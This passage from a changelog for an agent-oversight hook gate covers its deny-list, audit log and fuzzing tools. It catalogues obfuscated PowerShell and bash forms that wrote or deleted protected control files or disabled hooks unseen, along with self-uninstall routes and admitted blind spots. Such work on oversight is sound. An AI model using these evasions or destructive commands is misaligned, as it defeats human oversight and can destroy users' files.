  protected files, and counts every line where bash wrote a protected path and the deny-list
  passed it. Each line is checked twice before it runs: as written, against a closed list of
  the forms the generator uses, and as bash reads it, so a target outside the folder is never
  written. Standard library only; `--count`, `--seed`, `--show-misses` and `--json`; the exit
  status is 1 when there is a miss, and 3 when no miss was counted but the run is not clean
  (the gate raised on a line, a line timed out, bash wrote a protected path on fewer than one
  line in five, or the gate refused every line that wrote only ordinary files), with the
  reasons printed. The summary names the bash, the system and the seed. Tested in
  `tests/test_bash_check.py`.
- **`tools/pwsh_check.py`: check the deny-list against your own PowerShell.** The same
  comparison as `tools/bash_check.py`, made the same way, for the shell a coding agent uses
  on Windows. It generates PowerShell lines that write one small file (`Set-Content`,
  `Add-Content`, `Out-File`, `>`, `>>`, `New-Item`, `Copy-Item`) to a path spelled with
  quotes, here-strings, backticks, wildcards, variables, loop items, `Set-Location`,
  `Get-ChildItem` and the expressions that build a path (`+`, `-f`, `-join`, `-replace`,
  `.Replace()`, `.ToLower()`, `.ToUpper()`, `.Substring()`, `Join-Path`,
  `[IO.Path]::Combine`, letters given by their numbers). About one line in five writes or
  removes in another way: a .NET call (`[IO.File]::Delete`, `WriteAllText`, `AppendAllText`,
  `Copy`, `[IO.Directory]::Delete`), an item's `.CopyTo()`, the `Delete` method of the items
  a line gets or lists (called, named to `ForEach-Object` or to `.ForEach()`),
  `Compress-Archive`, a junction made by `New-Item` and a write under it, .NET's working
  folder set before a relative .NET write, or a function whose value is the path. What such
  a line removes is checked to lie inside the throwaway folder before it runs. About one
  line in three is then dressed in a form a review found
  the deny-list did not read: runs of blanks or tabs, a backtick before a newline, a sum as
  a method's argument, `ForEach-Object` with its parameters, `.ForEach({ })` and `switch`,
  a value built in a loop with `+=`, a text that adds nothing, a listing held in a
  variable, a one-letter `-N`, `New-Variable`, a long variable name; and about one in eight
  is wrapped as a string given to `Invoke-Expression` in one of ten spellings (`iex`, a
  variable, a pipe, `[scriptblock]::Create`). It runs each line in Windows PowerShell (or
  PowerShell 7 with `--shell pwsh`) inside a throwaway folder of decoy protected files, and
  counts every line where PowerShell wrote a protected path and the deny-list passed it.
  Standard library only; `--count`, `--seed`, `--shell`, `--show-misses` and `--json`; the
  exit status is 1 when there is a miss. On Windows PowerShell 5.1.26100 under Windows 11,
  `python tools/pwsh_check.py --count 1000 --seed 1` and `--count 2000` with `--seed 2` to
  `--seed 7` ran 13,000 lines, of which 9,813 wrote a protected path, and each of the seven
  commands counts 0 misses. (With the lines the tool wrote before it gained the other ways
  to write, 9,707 wrote one, and 2,310 of those passed the deny-list as it stood before the
  first fix listed under Fixed.) Tested in `tests/test_pwsh_check.py`.
- **A `NOTICE` file.** The repository root and each adapter now carry a `NOTICE` with the
  copyright line, and every package lists it in `license-files` beside `LICENSE`, so each wheel
  ships it in `dist-info/licenses/`. `tests/test_adapter_packages.py` pins every copy to the
  root file. The licence is unchanged: Apache-2.0.
- **A Codex CLI `PreToolUse` hook** (`recusal.codex`, [#290](https://github.com/philpaz/recusal/issues/290)).
  `recusal init --host codex` scaffolds `.codex/hooks/recusal_gate.py` and registers it in
  `.codex/hooks.json` for every tool with `"onFailure": "block"`; `--scope user` registers it
  for every project. A refusal is the deny JSON on stdout, the reason on stderr and exit code
  2; a clean call writes nothing. `recusal doctor --host codex` checks the registration and
  reads files only. Codex runs the hook only after you trust it.
- **An audited Codex gate: `recusal init --host codex --audit PATH`** (with `--scope user`
  too). The gate records its decisions to a hash-chained audit log, and a call whose decision
  cannot be recorded is refused, with the reason on stderr and exit 2; when that refusal
  cannot be recorded either (the gate's time ran out and the log stayed locked), stderr
  says it is not on record. A relative `PATH` is
  resolved against `--dir` when `init` runs, and the gate holds the absolute path. Each entry
  is the answer written to Codex: `decision` (`deny` or `defer`), the input's fingerprint,
  `decided_by` (`policy`, or the gate's own refusal such as `gate:timed_out` or
  `gate:malformed_event`), and `execution: "not_reported"`, since Codex reports nothing back
  to a `PreToolUse` hook once it has the answer. When the gate's time runs out, its refusal
  is recorded as `gate:timed_out` and the policy's record is kept off the log, or, when that
  record was already written, followed by the refusal's entry naming it (`supersedes_seq`,
  `supersedes_hash`). `recusal doctor --host codex` reports whether the gate is audited,
  where its log is, and whether it can be written, creating nothing. A gate installed
  without `--audit` is the same, byte for byte, as before. The gate protects its own log
  wherever it is, in either posture: a write, truncation, move or delete of the log or its
  `.lock` file, through the shell or a file tool, is refused when it names the log by its
  absolute path, from the project folder or from the home folder, and reading it stays
  allowed. The deny-list also reads a line's words under each folder it moves into (`cd`,
  `pushd`, `Set-Location`) and with each variable the line sets read as its value, for
  every deny-list user, and in an audited gate refuses moving or removing the log's folder
  or a folder between it and the project. A path a program computes (`python -c` joining
  its parts) is not seen by the deny-list; the allowlist posture covers it. Keeping the log
  under `.codex/hooks` is recommended. A stall inside the write of a policy deny gives Codex
  the timeout's reason, and a gate ended during a slow write can leave a part-written last
  line, which refuses every later call until `recusal audit repair`; the README states both.
  Tested in `tests/test_codex_audited.py`.
- **The deny-list and the allowlist read Codex file edits** in the Codex gate, which builds
  them with `patch_tool=True` (and the deny-list with `CODEX_READ_ONLY_TOOLS`); the defaults
  read a tool named `apply_patch`, `view_image`, `spawn_agent`, `update_plan` or
  `request_user_input` as before. An `apply_patch`, or a patch sent
  through the shell as `apply_patch <<'EOF'` (which Codex applies as a patch), is judged by the
  files it names, in each form Codex or Windows can land it on (`..` joined, trailing dots
  dropped), never as a shell command; deleting a secret file through a patch is refused too. `.codex/hooks`, `codex/config.toml`,
  `codex/requirements.toml` and `codex/managed_config.toml` are protected paths by default, and
  in the Codex gate `spawn_agent` is treated like `agent`. A patch applied in a control
  folder, after `cd`, `pushd`, `Set-Location`, `sl` or `Push-Location`, is refused however
  the patch reaches it.
- **The audit surface `codex.pretooluse`** is reserved for the Codex hook: `decide()` refuses it.
- **The Codex hook refuses starting an interactive shell or interpreter** (a bare `bash`,
  `python3 -`, `pwsh`, `ssh host`, `tmux`, `docker exec -it`): when the call asks for a
  terminal, Codex sends later input to it through `write_stdin`, which no hook sees.
- **`site-packages/`, `dist-packages/` and `pyvenv.cfg` are protected paths by default**, in
  both hosts: a `.pth` file there runs before the gate. Codex's folder is protected as well,
  by its path or written as `$CODEX_HOME` (`${CODEX_HOME:-...}`, `$env:CODEX_HOME`,
  `${env:CODEX_HOME}` and `%CODEX_HOME%` too), and the Codex deny-list gate protects the virtual
  environment running it.
- **The Codex hook refuses a call that can write when it runs inside a protected folder**
  (`.codex`, `.claude`, `.git`, `site-packages`, `dist-packages`, the recusal package, Codex's
  folder, the gate's virtual environment), in both postures: Codex lets the model choose each
  command's working folder, and there a bare `hooks.json` names a control file. A Codex app
  worktree under Codex's folder is a project like any other.
- **The deny-list reads PowerShell's aliases** (`ri`, `erase`, `ni`, `sc`, `ac`, `clc`, `mi`,
  `cpi`, `rni`, `sl`, `Set-Location`, `Push-Location`), **Windows short names** (`CODEX~1`,
  `SITE-P~1`) and **wildcards that match a protected folder** (after `~`, `$HOME` or
  `$env:USERPROFILE` too; a line whose wildcards would read more than 65,536 files and
  folders, or compare more than 1,048,576 names, is refused, as is one that would resolve
  more than 65,536 names, and so is one under a device path the gate does not read as a
  drive, and a call once its reading from disk passes 15 seconds or its reading and judging
  pass 30, all the commands it carries together (on Codex the gate process, when it reads
  the call itself and fails closed, as the gate `init` writes does, refuses a call whose
  policy and audit record have not finished in 45 seconds and ends, inside Codex's 60-second
  hook limit; it acts between the interpreter's steps, so one long call into C code (a regex
  match, a read from a hung disk) delays it until that call returns, and the deny-list keeps
  each such call short (a command value over 4,096 characters is refused before any reading
  of it; a path or other string is read in full, each of its readings worked out once));
  a volume's own name, `\\?\Volume{...}\`, is read as the drive Windows mounts it at, or
  refused where it has none; a wildcard under a network path is not read; on Linux and
  macOS a wildcard reaches dot names where the line names `dotglob`, `GLOBIGNORE` or zsh's
  `globdots` (case, `_`, `-`, quotes, escapes, braces and short substitutions aside),
  `set -4`, `zsh -4`, `setopt -m`, or a `(D)` qualifier after a wildcard, and ignores case
  where it names `nocaseglob`, zsh's `NO_CASE_GLOB` or its `(#i)` flag; `**` is read as
  zero to five folders, and at a word's end as every file and folder five deep, bash's
  `[[=o=]]` and `[[.o.]]` as the letter they name, and each piece of PowerShell's
  `-Path:value` and `a,b` on its own; a line is read again with its quotes
  joined, again with PowerShell's backtick and `` `u{...} ``, cmd's `^`, fish's `\xHH` and
  `\uXXXX`, bash's `$'...'` and a backslash-newline gone too, again with braces
  expanded and a variable (`$@` and `$*` too), a command's output, a backtick span, bash's
  extglob or zsh's pattern inside a word read as a wildcard (by balanced brackets, up to 256
  characters each; at the start of a word, a path part or a redirect's target only when the
  rest of that word holds a wildcard), and again once for each item of each loop's set, the
  loop replaced by its body with that item in it and the rest of the line kept (cmd's `for`
  with `%d` and `%~d`, its set split on blanks, `,`, `;` and `=`, and `/r` read as `**`
  below the folder it names; bash's `for` and `select` with `do ... done` or `{ ...; }`, on
  one line or several, a body ended by `;`, `&` or a newline and not by one inside quotes,
  read as that shell reads quotes; bash 5.2's `${f%x}`, `${f#x}`, `${f/x/y}` (`&` the text
  matched), case, `@U`, `@L`, slices and defaults worked out on the item, the loop's items
  split and unquoted as bash does it (`'...'`, `"..."`, `$'...'`, `$"..."` and backslashes;
  an item naming an expansion as written), each replacing form both as bash matches by
  default and with `nocasematch` (which the line may set in any spelling, or the shell's
  startup files), a quoted part of a pattern matched as its letters, a pattern matched
  without backtracking, and the line refused where a `${f/x/y}` would run on an item over
  1,024 characters or its pattern is one bash 5.2 reads in ways no one rule gives (`[!]...`
  or a `[` no `]` closes in a replacing form, `[=c=]` or `[.c.]` in a set, a range to `[` or
  past ASCII, a range tested on a letter past U+00FF, a range the locale's order answers
  differently on a line that names `shopt`, quotes, escapes, braces and expansions inside
  the name read through (a `shopt` whose name is built at run time, `$(echo shopt)`, is not
  seen), an `extglob` part, a replacing `*...\*`);
  loops inside loops and one after another, a loop over nothing with its body read once;
  each copy also with what a shell computes in it read as a wildcard), and
  a line is refused where its loops would make more than 256 such copies of the line as
  written, of it with its quotes joined, or of its loose reading, or a copy longer than
  4,096 characters; what a shell computes in other ways, such as zsh's `for x (...)` and
  its loops without `do` (PowerShell's loops are read: see the entry under Fixed), a
  `{ ...; }` body holding a `}` of its own, `while read`, a loop over `"$@"` or a variable
  copied from the loop's, is not read; a loop's item that is a wildcard is worked out as
  written, not as the names bash would match it to first (`for f in .c?dex; do cp x
  ${f/\?/X}/hooks.json; done` is not refused); on Windows `*` is read as PowerShell reads
  it,
  reaching dot folders, so a bash line such as `(cd */ && npm install)` is refused there),
  each read beside the
  line as written, never in its place and judged on its own, so the 4,096-character limit
  is the line's own, and
  refuses `perl -i`, `sponge`,
  and `git stash`, `clean`, `restore` and `checkout` on a control folder, also when the
  folder is written with trailing dots (`ren .git. x`), which Windows drops. An
  `apply_patch` call's other keys are read as any tool's are. Codex's profile
  files (`<name>.config.toml`), `.zshenv` and the files a login shell runs first
  (`.bash_profile`, `.bash_login`, `~/.profile`, `.zprofile`, `.zlogin`, `/etc/profile` and
  `/etc/profile.d/`), `.bashrc`, `/etc/bash.bashrc`, `.zshrc`, `/etc/zsh/zshrc`, `.kshrc`,
  `.mkshrc`, `.cshrc`, `.tcshrc`, `.bash_logout`, fish's `config.fish` and `conf.d/`, the
  PowerShell profiles (each host's `Microsoft.*_profile.ps1`, the all-hosts `profile.ps1`,
  `$PSHOME`'s, and `$PROFILE`) and cmd.exe's `AutoRun` key are protected paths, under the
  Claude Code hook
  too: Codex runs each command in a login shell and its shell snapshot reads `.bashrc` and
  `.zshrc`, so a line written there reaches every later command,
  and a path is read with its `.` and `..` folders resolved, an NTFS stream name
  (`.codex::$INDEX_ALLOCATION`, `::$DATA`) dropped and cmd.exe's `^` escape removed. A bash
  `$'...'` word is read as the text it makes (`$'\x2ecodex'` is `.codex`, `$'\x72\x6d'` is
  `rm`), under the Claude Code hook too; a name built by a command at run time
  (`$(printf ...)`) is still not read. Bash's brace expansion is read (`~/.bash{rc,_x}`).
  As before, any redirection in a line that names a protected path counts as a write to
  it, so reading a startup file with one (`cat ~/.bashrc 2>/dev/null`) is refused too.
  `sp`, PowerShell's alias for `Set-ItemProperty`, is a write.
- **The interactive-session check reads the command line with its quoting**: a shell started
  inside a command substitution (`$(bash)`, backticks, `<(bash)`) or after a separator in
  quotes (`bash -c "true; bash"`) is found, while quoted text, comments, here-strings and the
  body of a quoted heredoc are not read as commands. The line is read as bash reads it
  (assignments, arithmetic, `$'...'` with its escapes, heredoc end words in parts quoted,
  `case` arms, functions) and as PowerShell reads it (a backtick escapes, `<# #>` is a
  comment, blocks, groups, assignments, `Invoke-Expression`, `Start-Process -NoNewWindow`),
  and either finding counts. The terminal under its other names (`/dev/./stdin`,
  `/proc/self/fd/0`, `/dev/stderr`, `<&2`, `<(cat)`, cmd.exe's `CON` and `CONIN$`) is the
  session's input, and a pager or a screen editor in a pipeline, or a pager named again
  (`GIT_PAGER=less`), is a session. A command nested more than six levels deep,
  or longer than 32,768 characters, is refused rather than passed. `git commit -am`, short
  version options (`node -v`, `python -VV`) pass; `python -m pdb` is a prompt.
- **`recusal init --host codex` refuses a project hook in a linked git worktree**, where Codex
  reads project hooks from the root checkout, and leaves a `hooks.json` written in serde's array
  form for its author to edit. `recusal doctor --host codex` reports such a worktree, reads the
  older feature name `codex_hooks`, the profile `config.toml` selects and each profile file,
  and ignores hook state in a project `config.toml`, as Codex does.
- **`hooks.json` is read as Codex reads it, tested against 1,269 recorded cases**
  (`tests/fixtures/codex_hooks_file_oracle.json`): Codex's own serde types at `rust-v0.174.0`,
  built with the serde and serde_json versions and features its CLI uses
  (`tools/codex_serde_oracle`, which regenerates the fixture byte for byte).
- **The deny-list refuses moving or removing `.codex`**, like `.claude` and `.git`, and a shell
  command that starts a Codex with its hooks off (`--disable hooks`, `features.hooks=false` or
  `codex_hooks=false`, `--ignore-user-config`, a `projects` override,
  `--dangerously-bypass-hook-trust`, or another `CODEX_HOME`, or `HOME` on Linux and
  macOS, set for the Codex the same line starts), and `CODEX_HOME` saved for later sessions
  (`setx`, the user's environment, `launchctl setenv`).
- **`update_plan`, `view_image`, `request_user_input` and `spawn_agent`** (Codex tools that
  write nothing) are read-only in both Codex gates (`CODEX_READ_ONLY_TOOLS`,
  `CODEX_ALLOWLIST_READ_ONLY_TOOLS`); the default lists are unchanged.

### Changed

- **The default deny-list refuses more ways to remove the gate itself.** Removing the
  `recusal` package, or an adapter whose name contains it (`recusal-langchain` and the
  others), is now refused through `uv tool`, pipx, poetry, pdm, pipenv, conda, mamba and
  micromamba as well as pip and uv (`pipx uninstall recusal`, `uv tool uninstall recusal`,
  `poetry remove recusal`). New `protected_plugins` (default `("recusal-gate",
  "recusal")`): `claude plugin` or `codex plugin` with `uninstall`, `remove`, `rm`,
  `disable` or `delete` and the `recusal-gate` plugin or the `recusal` marketplace (or
  `--all`) is refused under the check `plugin_self_protection`, read as a protected tool's
  plugins are. Writes to Claude Code's `.claude/plugins/installed_plugins.json` and
  `.claude/plugins/known_marketplaces.json` are refused as protected paths. Installs are
  refused as before, through pip and uv only. npm, brew and the system managers are not
  read for the gate's package: none holds it, and npm's `recusal` is another project's
  package. Not read: a removal that names no package (`pipx uninstall-all`, `uv tool
  uninstall --all`). A nested Claude Code started without the gate is refused, as a
  nested Codex is: `claude` with `--bare`, `--safe-mode`, `--restricted`, a
  `--setting-sources` list that leaves out `user`, `project` or `local`, or
  `"disableAllHooks": true` in the line (inline in `--settings` or in a file the line
  writes); and `CLAUDE_CONFIG_DIR`, `CLAUDE_CODE_SIMPLE`, `CLAUDE_CODE_SAFE_MODE` or `HOME`
  set for the `claude` the same line starts, or the first three saved for later sessions
  (`setx`, the user's environment, `launchctl setenv`). An agent's attempt to install or
  reinstall the gate (`pip install recusal`, `claude plugin install recusal-gate@recusal`)
  is refused on purpose, as before: a reinstall can downgrade it, and the gate judges only
  the agent's calls, never what a person types in their own terminal. Every earlier
  refusal stands. The self-protection pin holds 34 more lines: 23 now
  refused, and 11 ruled as before. Tested in `tests/test_deny_list_self_off_switch.py`.
- **The docs describe what Recusal does, what was tested, and its known limits.** The FAQ,
  [`docs/WHY.md`](docs/WHY.md), [`docs/REFERENCES.md`](docs/REFERENCES.md) and the README
  say where Recusal sits and what it works with, and the comparison page `docs/LANDSCAPE.md` is
  retired. No code or behaviour changes.

### Fixed

- **The deny-list passed lines where PowerShell builds the protected path it writes**, found
  by `tools/pwsh_check.py` and by a review that ran its own lines in Windows PowerShell 5.1:
  - a path made by `+`, `-f`, `-join`, `-replace`, `[char]` of a number, `.Replace()`,
    `.ToLower()`, `.ToUpper()`, `.Substring()`, `.Remove()`, `.Insert()`, `.Trim()`,
    `Join-Path`, `[IO.Path]::Combine` or `[string]::Concat`
    (`Set-Content ('.co'+'dex\hooks.json') x`), or by several of them together, also as a
    method's argument and across a backtick before a newline;
  - a variable set to such a value or to a here-string
    (`$d = ('.cod{0}' -f 'ex'); Set-Content $d\hooks.json x`), however its name is spaced
    or long, set with `$a, $b = ...`, `+=`, `New-Variable` or `Set-Variable`, or built up by
    a loop (`foreach ($p in '.co','dex') { $d += $p }`);
  - a loop's item as the folder or the file: `foreach ($f in '.codex') { ... $f\hooks.json }`,
    `'.codex' | ForEach-Object { ... $_\hooks.json }` (`foreach`, `%`, `$PSItem`, with
    `-Process`, `-InputObject` or a stage between), `('.codex').ForEach({ ... })` and
    `switch ('.codex') { ... }`;
  - a file named apart from its folder: `New-Item -Path .codex -Name hooks.json` (`-N`);
  - the files of a folder that is protected or holds a protected file, listed into a
    command that writes: `Get-ChildItem home -File | Set-Content -Value x` (`gci`, `ls`,
    `dir`), also into a `ForEach-Object` block or a `foreach` loop, or held in a variable
    first (`$p = gci .codex; $p | Remove-Item`);
  - `Set-Location` (`cd`, `sl`, `chdir`, `Push-Location`) to a folder named by one of
    these forms or through a wildcard in every part of its name, then a write to a bare
    file name;
  - a copy into a control folder whose name is written with a quote inside it
    (`cpi .\seed.txt .\recu'sal'`);
  - a piece that adds nothing between the pieces of the name
    (`Set-Content ('.co' + $null + 'dex\hooks.json') x`, an empty method result, a command
    that prints nothing);
  - the same forms inside a string the line runs as a script: `Invoke-Expression` (`iex`)
    in its spellings, `powershell` or `pwsh` with `-Command`, a bare script or
    `-EncodedCommand`, `cmd /c`, `[scriptblock]::Create`, the call operator;
  - `Export-Csv`, `Export-Clixml`, `Start-Transcript` and `git config --file` naming a
    protected file.
  A new module, `recusal/_powershell.py`, reads a line in two ways, and the deny-list judges
  both beside the line as written, never in its place. The first works these forms out and
  gives the line with each value written where its form stood (PowerShell's loops are read
  out with the helper that reads bash's). The second works nothing out: it takes the texts
  written in each command and, where some of them, with any of the others left out, spell a
  protected name, writes that name after the command, whatever the first reading made of
  the line. Every line is read this way; no form has to be on the line first. A line past
  a cap is refused, never read in part: 16 copies from its loops, 64 readings or 16,384
  characters in them, 256 items, 64 variables, a 4,096-character value, 16 texts in a form
  not worked out, brackets 64 deep, scripts eight strings deep, 64 names spelled, 100,000
  steps; a `-replace` pattern is matched in steps bounded by its size. Each line is refused
  now as a Bash command, by the Codex policy and under another tool's command key, with the
  lines of ordinary work that still pass and the longest lines timed in a child process,
  in `tests/test_deny_list_powershell_build.py`; the review's lines, each with PowerShell's
  own answer (282 that wrote a protected file, 48 of ordinary work in a git repository), are
  in `tests/fixtures/powershell_review_cases.json`, tested in
  `tests/test_deny_list_powershell_review.py`. The tool's count of over-refusals (lines
  refused after which no protected path differed) over its seven runs, with the lines it
  wrote then, went from 412 to 544: of the 132 lines added, 63 aim at a protected path through a `` `u{...} ``
  escape, which PowerShell 7 reads and Windows PowerShell 5.1 does not; 55 list a protected
  folder through a wildcard in the folder's name, or give what the listing finds to a
  write as its `-Path`, where Windows PowerShell 5.1 takes the files' names alone and
  writes them in the folder the line runs in; 6 spell a protected folder with a trailing
  dot before a change of folder or with quotes inside a bare word; and 8 are lines of
  ordinary work refused at the cap of 16 texts in a form that is not worked out. A listing
  of a folder that is not there where the gate reads is judged as the protected names that
  begin with the folder, so `$files = gci .codex; $files | Set-Content -Value x` is
  refused from whatever folder the gate is asked in; the tool writes the files a listing
  finds held in a variable, in brackets, given one by one by a loop and as a `-Path`. A
  listed folder written with `\` is opened with the system's own separator, and what a
  listing hides without `-Force` is read as PowerShell reads it on each system (the hidden
  attribute on Windows, a dot before the name elsewhere). The README and `SECURITY.md`
  state what this reading costs and what it still does not see.
- **The deny-list passed lines where PowerShell writes or removes a protected path by a way
  it did not take for a write**, found by a second review that ran its own lines in Windows
  PowerShell 5.1. The path could be written out in full on the line. Now refused:
  - a .NET call: `[IO.File]::Delete('.codex\hooks.json')`,
    `[IO.Directory]::Delete('.codex', $true)`, and any static call on `[IO.File]` or
    `[IO.Directory]` whose method's name begins with `Delete`, `Copy`, `Move`, `Replace`,
    `Create`, `Write`, `Append`, `Encrypt`, `Decrypt`, `Set` or `Open` (not `OpenRead` or
    `OpenText`); `IO.StreamWriter`, `IO.FileStream`, `[IO.Compression.ZipFile]` and Visual
    Basic's `FileIO.FileSystem`;
  - an item's own method: `(gi .git\hooks\pre-commit).Delete()`,
    `(gi seed.txt).CopyTo('.codex\hooks.json', $true)`, and `.MoveTo()`, `.Create()`,
    `.CreateText()`, `.AppendText()`, `.OpenWrite()`, `.Open()`, `.Encrypt()`,
    `.Decrypt()`, `.SetAccessControl()`, `.CreateSubdirectory()`,
    `.CreateAsSymbolicLink()`; a file's `.Replace()` on an item got in brackets or cast to
    `[IO.FileInfo]`;
  - a method called on what a listing finds, judged as a write of the listing: held
    (`$f = gci -Directory; $f.Delete($true)`), piped
    (`gci -Force -Directory | % { $_.Delete($true) }`), named (`% Delete $true`,
    `ForEach-Object -MemberName Delete`, `.ForEach('Delete', $true)`) or in a loop
    (`foreach($x in $f){ $x.Delete($true) }`);
  - `Compress-Archive` and `Expand-Archive`; `Clear-Item` and `Set-Item` (`cli`, `si`) are
    taken for a write too, though neither wrote a file when it was run;
  - a link made by `New-Item` (`-ItemType Junction`, `SymbolicLink`, `HardLink`) on a line
    that names a protected folder, or to the folder the line runs in; and the name of a
    link the line makes (by `New-Item`, `mklink` or `ln`) is read as the folder it is to, so
    `ni -ItemType Junction -Path j -Target .codex; sc j\hooks.json x` is a write of
    `.codex\hooks.json`;
  - `[Environment]::CurrentDirectory` set, or `[IO.Directory]::SetCurrentDirectory` called,
    before a .NET call writes a relative path: read as a change of folder;
  - a function the line defines: `function f { '.co'+'dex' }; sc "$(f)\hooks.json" x`. A
    block that is one value is worked out; any other has its texts judged as the texts of
    the command that calls it;
  - letters given by their numbers: 46, 99, 111, 100, 101 and 120 cast to `[char[]]` and
    joined are `.codex`. Read with `-join`, `[string]::new`, `[string]::Join`,
    `[string]::Concat`, `-as [char[]]`, `ForEach-Object { [char]$_ }`, hexadecimal numbers,
    and `[Text.Encoding]::ASCII.GetString` or `UTF8.GetString` of a `[byte[]]` list.

  Found beside these while the fix was made, and refused now: a listing of the folder the
  line runs in when that folder is named another way (`gci (pwd) -Force | ri -Recurse`,
  `(Get-Location)`, `"$pwd"`, `$pwd.Path`, `(Resolve-Path .)`, `(gi .)`,
  `[Environment]::CurrentDirectory`); a .NET listing
  (`[IO.Directory]::GetDirectories("$pwd") | % { [IO.Directory]::Delete($_, $true) }`,
  `(gi .).GetDirectories()`, the `Enumerate` calls); a listing filtered by a Windows short
  name (`-Filter CODEX~1`); a folder made an item by a cast
  (`([IO.DirectoryInfo]'.codex').Delete($true)`); and what a call is given in its brackets
  when that is worked out (`$f.CopyTo('.co'+'dex\hooks.json', $true)`).
  `tools/pwsh_check.py` now writes these forms: of the 9,813 lines of its seven runs that
  wrote a protected path, the deny-list as it stood before this fix passed 1,808 (135, 272,
  290, 300, 251, 271 and 289 by seed), and now passes none. Its count of over-refusals
  over the seven runs went from 420 to 704, each of the 420 still among them: 79 of the 284
  added archive into a `.zip` named after a protected file;
  most of the rest aim one of the new forms at a protected path where PowerShell wrote
  nothing (a file to delete that is not there, a `` `u{...} `` escape Windows PowerShell
  5.1 does not read, a listing that finds nothing); and the others are the costs this
  entry and the next state: a folder removed with all it holds whatever the folder
  (`[IO.Directory]::Delete('src', $true)`), `Delete` on a listing made after a change of
  folder, judged as a wildcard as it is for `Remove-Item`, and COM's file system object
  given a path that is not read. The figures for the deny-list before this fix come from
  running the same seven commands with this tool and that deny-list. The review's lines and the ones tried beside them,
  each with PowerShell's own answer, are added to
  `tests/fixtures/powershell_review_cases.json`, which now holds
  606 lines: 473 wrote a protected file and each is refused, 59 are ordinary work in a git
  repository and each passes. Tested in `tests/test_deny_list_powershell_build.py` and
  `tests/test_deny_list_powershell_review.py`. The README and `SECURITY.md` list the set of
  writers and what is still outside it: a method of any other .NET type, one reached by
  reflection, a file's `.Replace()` on an item held in a variable or piped, a property set
  on an item, a hard link made by `fsutil`, and numbers worked out before they are letters.
- **A listing was read only in the folder the gate runs in**, found by a review of the fix
  above before it was merged. The items a line lists and then removes, moves or writes
  were judged from the folder the gate runs in, so the same line passed when the listing
  was of the home folder or of a folder above, or was made after a change of folder:
  `gci ~ -Force | % { $_.Delete() }`, `gci $env:USERPROFILE -Force | Remove-Item`,
  `cd ~; gci -Force | ri -Force`, `gci .. -Force -Directory | % { $_.MoveTo('x') }`. That
  held for every command and method a listing was given to, and for a wildcard after a
  change of folder in any shell (`cd ~; Remove-Item .c*`, `cd ~ && rm -f .c*/hooks.json`).
  Now one reading serves them all:
  - the home folder (`~`, `$HOME`, `$env:USERPROFILE`, `$env:HOME`, or a variable the line
    sets to one of them) is listed where this system has it, as a wildcard under it
    already was;
  - a wildcard, and a listing judged as one, is read under each folder the line moves into
    (`cd`, `Set-Location`, `pushd`, .NET's working folder), one move after another; a line
    with a wildcard that moves into more than 16 folders is refused;
  - the folder may be given by a command that gets it: in brackets
    (`gci (Resolve-Path ~)`), held in a variable, or piped in (`gi .. | gci`);
  - a listing of a folder above the one the line runs in holds the folder on the way down
    to it, and each folder on that way is read too, so moving or renaming it is judged as
    moving what it holds;
  - with `-Force`, a wildcard given to `Get-Item` gets the names that begin with a dot
    where a dot hides a name (`gi * -Force | ri` passed on Linux and macOS), and a listing
    with `-Force -Recurse` reaches one hidden folder down there.

  And a folder removed with all it holds is now refused however it is spelled, as
  `Remove-Item -Recurse` and `rm -r` already were whatever the folder: the aliases `ri`,
  `rd`, `rmdir`, `del` and `erase` with `-Recurse`, shortened or not (`ri build -r` passed);
  `.Delete($true)` on an item; `Delete` named for each item with its argument
  (`% Delete $true`, `.ForEach('Delete', $true)`); and
  `[IO.Directory]::Delete('build', $true)`. This refuses those lines for an ordinary folder
  too. `tools/pwsh_check.py` now also lists a folder above the file's own whole, named to
  the listing or moved into first, and removes what it finds. The figures in
  the entry above are of the tool as it is now. Tested in `tests/test_deny_list_powershell_build.py` (429 lines that list another folder into a command or a method, each refused where the
  folder holds a control folder and each passing where it holds none) and
  `tests/test_deny_list_powershell_review.py`. Still not seen, and listed in the README: a
  folder that is not written on the line (a variable the line never sets, an environment
  variable other than the home folder's, the home folder asked of .NET), and what lies
  under an item listed beyond the folders on the way to the one the line runs in.
- **The deny-list passed a writer, a type or a parameter spelled another way**, found by a
  second review of the two fixes above before they were merged. Each of these wrote,
  moved or removed a control folder or a file in one and passed; each is now refused:
  - a method named to `ForEach-Object` with its parameters in another order or shortened
    (`gi .codex | % -ArgumentList $true -MemberName Delete`, `-Args`, `-a`);
  - a file type by its last name after `using namespace System.IO` (`[File]::Delete`,
    `[Directory]`, `[FileInfo]`, `[DirectoryInfo]`, `[StreamWriter]`, `[FileStream]`,
    `[ZipFile]`, `[FileSystem]`), with blanks or an assembly in its brackets
    (`[ IO.File ]`, `[System.IO.File, mscorlib]`), made from its name
    (`[type]'IO.File'`, `-as [type]`, `GetType('System.IO.File')`) or held in a variable
    (`$f = [IO.File]; $f::Delete(...)`);
  - a member that is not a word of the line (`$m = 'Delete'; [IO.File]::$m(...)`,
    `$f.$m()`, `$f.('Del' + 'ete')()`, `% $m`): the call is taken for a writer;
  - a method group's `Invoke` (`(gi x).Delete.Invoke()`, `$_.MoveTo.Invoke('x')`), and a
    method held to be called later (`$m = (gi .codex).Delete; $m.Invoke($true)`);
  - recursion read wrongly. PowerShell turns the argument of `.Delete(x)` into a yes or a
    no and a text is a yes, so `(gi .).Delete('0')`, `.Delete(0+1)`, `.Delete("$false")`,
    `[IO.Directory]::Delete('.', '0')`, `% Delete '0'` and `.ForEach('Delete', '0')`
    removed the folder with all it holds and passed. The rule is now the other way
    round: the argument counts as no recursion only when there is none or it is exactly
    `$false` or `0`;
  - .NET's working folder set by `+=` or by its setter
    (`[Environment]::CurrentDirectory += '\.codex'`,
    `[Environment]::set_CurrentDirectory('.codex')`);
  - `Get-ChildItem`'s short parameter names. `-s` is `-Recurse` and was read as
    `-System`; `-af`, `-ad`, `-d`, `-h`, `-ah`, `-lp` and a switch given a value
    (`-Force:$true`) are read as PowerShell reads them, so `gci -s -File | Clear-Content`
    is refused. A listing with `-Recurse` on a folder that can be read now names the
    protected items under each control folder that folder holds, at any depth
    (`gci -Force -Recurse -Filter pre-commit | Remove-Item` passed);
  - a hashtable written on the line and given whole to a command
    (`$h = @{LiteralPath = '.git'; Recurse = 1; Force = 1}; ri @h`,
    `$a = @{Recurse = 1; File = 1}; gci @a | Clear-Content`): read as the parameters it
    holds. `-Recurse` made a default through `$PSDefaultParameterValues` is refused too;
  - COM's file system object and shell (`DeleteFolder`, `DeleteFile`, `MoveFolder`,
    `MoveFile`, `CopyFolder`, `CopyFile`, `CreateTextFile`, `OpenTextFile`, `CreateFolder`,
